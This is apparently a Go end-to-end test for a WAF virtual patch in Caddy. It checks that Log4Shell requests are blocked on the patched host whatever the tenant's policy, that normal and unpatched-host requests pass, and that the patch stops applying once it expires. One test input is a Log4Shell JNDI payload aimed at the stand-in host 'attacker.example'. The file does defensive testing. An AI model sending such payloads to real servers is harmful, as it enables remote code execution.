//go:build waf_real_caddy

// A virtual patch against the Caddy release asset (#4112): the patch handler
// loads, blocks the exploit whatever the tenant policy, passes a normal
// request, and is gone once it expires. Run by
// .github/workflows/waf-caddy-e2e.yml with WAF_CADDY_BIN.

package app

import (
	"net/http"
	"testing"
	"time"

	"github.com/footprintai/containarium/internal/caddytest"
)

func TestWAFRealCaddy_VirtualPatch(t *testing.T) {
	const patched, neighbour = "patched.waf.test", "neighbour.waf.test"
	c := caddytest.Start(t, "WAF_CADDY_BIN", patched, neighbour)
	ip, port, hits := caddytest.Backend(t)

	src := &patchedWAF{staticWAF: staticWAF{def: RouteWAF{Tenant: "acme"}}, block: true,
		patches: map[string][]IngressPatch{patched: {log4shellPatch("p1", patchEpoch.Add(time.Hour))}}}
	p := NewProxyManager(c.AdminURL, "waf.test").OfferWAF()
	p.SetIngressWAFSource(src)
	now := patchEpoch
	withClock(p, &now)
	job := NewRouteSyncJob(nil, p, 0)
	routes := []*RouteRecord{dbRoute(patched, ip, port, RouteProtocolHTTP), dbRoute(neighbour, ip, port, RouteProtocolHTTP)}
	sync := func(step string) {
		t.Helper()
		if err := job.syncHTTPRoutes(routes); err != nil {
			t.Fatalf("%s: sync: %v", step, err)
		}
		if o, ok := patchOutcomeFor(t, p, patched); ok && !o.Applied {
			t.Fatalf("%s: patch not applied: %s", step, o.Reason)
		}
	}
	jsonExploit := caddytest.Request(patched, "POST", "application/json", `{"name":"${jndi:ldap://attacker.example/a}"}`)

	for _, tenant := range []struct {
		name string
		rw   RouteWAF
	}{
		{"tenant OFF", RouteWAF{Tenant: "acme"}},
		{"tenant DETECT", optedIn("acme", IngressWAFPolicy{})},
	} {
		src.def = tenant.rw
		sync(tenant.name)
		c.Expect(t, hits, tenant.name+", Log4Shell", patched, caddytest.Log4Shell(t, patched), http.StatusForbidden, false)
		c.Expect(t, hits, tenant.name+", Log4Shell in a JSON body", patched, jsonExploit, http.StatusForbidden, false)
		c.Expect(t, hits, tenant.name+", plain GET", patched, caddytest.Request(patched, "GET", "", ""), http.StatusOK, true)
		c.Expect(t, hits, tenant.name+", Log4Shell to an unpatched host", neighbour, caddytest.Log4Shell(t, neighbour), http.StatusOK, true)
	}

	// Expired: nothing removed it from the source, and the exploit's bytes
	// reach the server again.
	src.def = RouteWAF{Tenant: "acme"}
	now = patchEpoch.Add(time.Hour)
	sync("expired")
	if _, ok := patchOutcomeFor(t, p, patched); ok {
		t.Error("an expired patch is reported")
	}
	c.Expect(t, hits, "expired, Log4Shell", patched, caddytest.Log4Shell(t, patched), http.StatusOK, true)
	c.Expect(t, hits, "expired, plain GET", patched, caddytest.Request(patched, "GET", "", ""), http.StatusOK, true)
}
